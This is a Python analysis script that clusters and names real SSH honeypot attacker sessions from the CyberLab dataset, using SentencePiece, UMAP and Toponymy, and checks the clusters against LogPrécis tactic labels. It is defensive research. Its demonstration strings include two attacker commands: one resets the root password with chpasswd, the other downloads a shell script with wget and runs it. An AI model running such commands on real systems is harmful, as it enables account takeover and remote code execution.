"""SSH honeypot sessions: download, blank the randomness, SentencePiece vocabulary, map, and name with Toponymy.

Data: the CyberLab honeynet dataset (Sedlar, Kren, Štefanič Južnič and Volk, 2020, doi:10.5281/zenodo.3687527,
CC BY 4.0), Cowrie SSH honeypots on about 50 servers, May 2019 to February 2020, in the copy packaged by LogPrécis
(https://github.com/SmartData-Polito/logprecis): 233,038 distinct sessions plus LogPrécis's MITRE-tactic predictions,
used only to check the result. About 300 MB. These are real attacker commands: read them, never run them.

1. Blank random-looking names, IP addresses and numbers, so copies of one bot script read the same.
2. A SentencePiece vocabulary learned from the commands; information-weighted piece 1-3-grams; Hellinger rows.
3. UMAP straight on the sparse matrix; Toponymy (Cohere command-a) names the clusters from the blanked sessions.
4. Checks: bots clustered and one-offs left out; agreement with the LogPrécis tactic fingerprints.

Run from prep/ (COHERE_API_KEY in the environment):  .venv/bin/python honeypot_fit.py
Writes out/fits/honeypot_{topics.json,map.npz,sessions.parquet}, read by fit_honeypot.py and the honeypot scripts.
"""

import itertools
import json
import re
import string
import urllib.request

from paths import CYBERLAB, FITS

import numpy as np
import pandas as pd
import scipy.sparse as sp

DATA_DIR = CYBERLAB
OUT_DIR = FITS
RAW = "https://raw.githubusercontent.com/SmartData-Polito/logprecis/main/1.Dataset"

SAMPLE_SIZE = 20_000        # distinct sessions to map and name; the full set is 233k
MIN_CLUSTER_SIZE = 50       # a bot family needs this many sessions to count as a cluster
VOCAB_SIZE = 8000
EMBEDDING_MODEL = "all-mpnet-base-v2"
LLM_MODEL = "command-a-03-2025"


# ## 1. Download the sessions and the LogPrécis predictions (about 300 MB)


DATA_DIR.mkdir(parents=True, exist_ok=True)
csv_path = DATA_DIR / "cyberlab_data.csv"
if not csv_path.exists():
    with csv_path.open("wb") as out:
        for c in string.ascii_lowercase[:24]:
            with urllib.request.urlopen(f"{RAW}/Inference/Chunks/cyberlab_chunk_a{c}") as response:
                out.write(response.read())
predictions_path = DATA_DIR / "logprecis_predictions.parquet"
if not predictions_path.exists():
    urllib.request.urlretrieve(f"{RAW}/Inference_with_predictions/logprecis_predictions.parquet", predictions_path)

sessions = pd.read_csv(csv_path).drop_duplicates("session").reset_index(drop=True)
sessions["session"] = sessions["session"].astype(str)
print(f"{len(sessions):,} distinct sessions")
for text in sessions["session"].sample(2, random_state=1):
    print(text[:300], "\n")


# ## 2. Blank out the randomness
# 
# The same normalisation gives each session a *template*. Counting how often a template occurs across
# all 233k sessions tells bots (thousands of copies) from one-offs (seen once), which we use later to
# check the clustering.


IP = re.compile(r"\b\d{1,3}(\.\d{1,3}){3}(:\d+)?\b")
RANDOM = re.compile(r"\b(?=[A-Za-z0-9]*\d)(?=[A-Za-z0-9]*[A-Za-z])[A-Za-z0-9]{5,}\b|\b[A-Z]{5}\b|\b[a-f0-9]{8,}\b")
NUMBER = re.compile(r"\b\d+\b")


def normalise(session):
    return " ".join(NUMBER.sub("<N>", RANDOM.sub("<R>", IP.sub("<IP>", session))).split())


sessions["template"] = sessions["session"].map(normalise)
sessions["copies"] = sessions["template"].map(sessions["template"].value_counts())
print(f"{sessions['template'].nunique():,} templates")
print(normalise('cat /proc/cpuinfo | grep name | wc -l ; echo "root:86P6K25vZFnu" | chpasswd | bash ; echo "321" > /var/tmp/.var03522123'))


# ## 3. LogPrécis tactics, and the sample
# 
# LogPrécis tags every word with a MITRE tactic; collapsing runs gives a *fingerprint* such as
# `Discovery>Persistence>Discovery>Execution`. It is used only to check the clusters.


predictions = pd.read_parquet(predictions_path)
tactic_runs = dict(zip(
    predictions["sequence_words"].map(" ".join),
    predictions["sequence_predictions"].map(lambda t: [k for k, _ in itertools.groupby(t)]),
))
runs = sessions["session"].map(lambda s: tactic_runs.get(" ".join(s.split())))
sessions = sessions[runs.notna()].reset_index(drop=True)
runs = runs[runs.notna()].reset_index(drop=True)
sessions["fingerprint"] = runs.map(">".join)
sessions["tactics"] = runs.map(lambda t: "+".join(sorted(set(t))))

sample = sessions.sample(min(SAMPLE_SIZE, len(sessions)), random_state=0).reset_index(drop=True)
sample["kind"] = pd.cut(sample["copies"], [0, 1, 99, np.inf], labels=["one-off", "small bot (2-99)", "big bot (100+)"])


# ## 4. A vocabulary learned from the commands


import sentencepiece as spm

model_path = DATA_DIR / "shell_pieces.model"
if not model_path.exists():
    training = DATA_DIR / "shell_pieces_train.txt"
    lines = sessions["template"].sample(min(100_000, len(sessions)), random_state=0)
    training.write_text("\n".join(s[:4000] for s in lines))
    spm.SentencePieceTrainer.train(
        input=str(training), model_prefix=str(model_path.with_suffix("")), vocab_size=VOCAB_SIZE,
        model_type="unigram", character_coverage=1.0, max_sentence_length=20000, minloglevel=2,
    )
pieces = spm.SentencePieceProcessor(model_file=str(model_path))
print(pieces.encode(normalise("cd /tmp && wget http://1.2.3.4/x.sh && chmod +x x.sh && ./x.sh"), out_type=str))


# ## 5. Weight the pieces and map the sparse matrix


from sklearn.feature_extraction.text import CountVectorizer
from sklearn.preprocessing import normalize
from vectorizers.transformers import InformationWeightTransformer
import umap


def piece_ngrams(text):
    p = pieces.encode(text, out_type=str)
    return p + [" ".join(p[i:i + k]) for k in (2, 3) for i in range(len(p) - k + 1)]


counts = CountVectorizer(analyzer=piece_ngrams, min_df=5).fit_transform(sample["template"])
weighted = sp.csr_matrix(InformationWeightTransformer().fit_transform(counts), dtype=np.float32)
piece_vectors = sp.csr_matrix(np.sqrt(normalize(weighted, norm="l1")))
print(f"{piece_vectors.shape[0]:,} sessions x {piece_vectors.shape[1]:,} piece n-grams")

# copies of one bot script are identical rows; unique=True lays each out once and stacks the copies
coords = umap.UMAP(n_neighbors=30, min_dist=0.1, metric="cosine", unique=True).fit_transform(piece_vectors)


# ## 6. Name the clusters with Toponymy
# 
# Toponymy clusters the map, then uses a sentence-transformer for its text side: keyphrases, exemplar
# sessions, and matching subtopics to topics. It reads the normalised sessions, cut to 1,000
# characters, so names describe behaviour rather than one bot's random passwords.


from sentence_transformers import SentenceTransformer
from toponymy import Toponymy, ToponymyClusterer
from toponymy.cluster_layer import ClusterLayerSummaryText
from toponymy.llm_wrappers import AsyncCohereNamer

texts = sample["template"].str.slice(0, 1000).tolist()
embedder = SentenceTransformer(EMBEDDING_MODEL)
text_vectors = embedder.encode(texts, batch_size=64, normalize_embeddings=True, show_progress_bar=True)

topic_model = Toponymy(
    llm_wrapper=AsyncCohereNamer(
        model=LLM_MODEL,
        max_concurrent_requests=16,
        llm_specific_instructions=(
            "Write every topic name as plain English words separated by single spaces: no underscores, "
            "no camelCase and no words run together. Keep names to at most six words and never leave a name empty."
        ),
    ),
    text_embedding_model=embedder,
    clusterer=ToponymyClusterer(min_clusters=4, base_min_cluster_size=MIN_CLUSTER_SIZE),
    layer_class=ClusterLayerSummaryText,
    object_description=(
        "SSH honeypot sessions (the shell commands one attacker typed after logging in, separated by ' ; '; "
        "<R>, <IP> and <N> stand for random names, IP addresses and numbers)"
    ),
    corpus_description="Cowrie SSH honeypots on about 50 university and company servers in the EU and US, May 2019 to February 2020",
    exemplar_delimiters=["<SESSION>\n", "\n</SESSION>\n\n"],
)
# facility_location fails on clusters over 4,096 sessions in this Toponymy (int64 k-NN graph indices)
topic_model.fit(texts, text_vectors, coords, exemplar_method="central")
print("topics per layer:", [len(names) for names in topic_model.topic_names_])


# ## 7. How good is the clustering?
# 
# - **Bots in, one-offs out.** The share of each kind of session left unclustered. Big bots should
#   almost all be clustered; one-offs mostly not (though a one-off can still be a variant of a known bot).
# - **Agreement with LogPrécis.** Of a session's 10 nearest neighbours, how many share its tactic
#   fingerprint; and for the clusters, *homogeneity* (does a cluster hold one fingerprint?) and adjusted
#   mutual information. Fingerprints are coarse, so homogeneity matters more than completeness.
# 
# The same checks run on a map of the sentence embeddings already computed for Toponymy.


from pynndescent import NNDescent
from sklearn.metrics import adjusted_mutual_info_score, homogeneity_score

fingerprint = sample["fingerprint"].to_numpy()


def fingerprint_agreement(vectors, k=10):
    ids = NNDescent(vectors, metric="cosine", n_neighbors=k + 1).neighbor_graph[0][:, 1:]
    return (fingerprint[ids] == fingerprint[:, None]).mean()


def cluster_checks(labels):
    clustered = labels >= 0
    row = {"clusters": int(labels.max() + 1)}
    row |= {f"unclustered: {kind}": (~clustered[sample["kind"] == kind]).mean() for kind in sample["kind"].cat.categories}
    row["fingerprint homogeneity"] = homogeneity_score(fingerprint[clustered], labels[clustered])
    row["fingerprint AMI"] = adjusted_mutual_info_score(fingerprint[clustered], labels[clustered])
    return row


embedding_coords = umap.UMAP(n_neighbors=30, min_dist=0.1, metric="cosine", unique=True).fit_transform(text_vectors)
embedding_clusters = ToponymyClusterer(min_clusters=4, base_min_cluster_size=MIN_CLUSTER_SIZE).fit(embedding_coords, text_vectors)

print(f"fingerprint agreement@10: SentencePiece {fingerprint_agreement(piece_vectors):.2f}, "
      f"sentence embedding {fingerprint_agreement(text_vectors):.2f}, "
      f"chance {(sample['fingerprint'].value_counts(normalize=True) ** 2).sum():.2f}")
rows = {f"SentencePiece, layer {i}": cluster_checks(l.cluster_labels) for i, l in enumerate(topic_model.cluster_layers_)}
rows |= {f"sentence embedding, layer {i}": cluster_checks(l.cluster_labels) for i, l in enumerate(embedding_clusters.cluster_layers_)}
print(pd.DataFrame(rows).T.round(2).to_string())


# ## 9. Save the result for later comparison


OUT_DIR.mkdir(parents=True, exist_ok=True)
result = {
    "embedding_model": EMBEDDING_MODEL,
    "llm": LLM_MODEL,
    "n_sessions": len(sample),
    "layers": [
        {
            "names": topic_model.topic_names_[i],
            "summaries": topic_model.topic_summaries_[i],
            "sizes": [int((topic_model.cluster_layers_[i].cluster_labels == c).sum()) for c in range(len(topic_model.topic_names_[i]))],
        }
        for i in range(len(topic_model.cluster_layers_))
    ],
}
(OUT_DIR / "honeypot_topics.json").write_text(json.dumps(result, indent=1))
np.savez_compressed(
    OUT_DIR / "honeypot_map.npz",
    coords=coords,
    labels=np.stack([layer.cluster_labels for layer in topic_model.cluster_layers_]),
)
sample.to_parquet(OUT_DIR / "honeypot_sessions.parquet")
print("saved to", OUT_DIR.resolve())

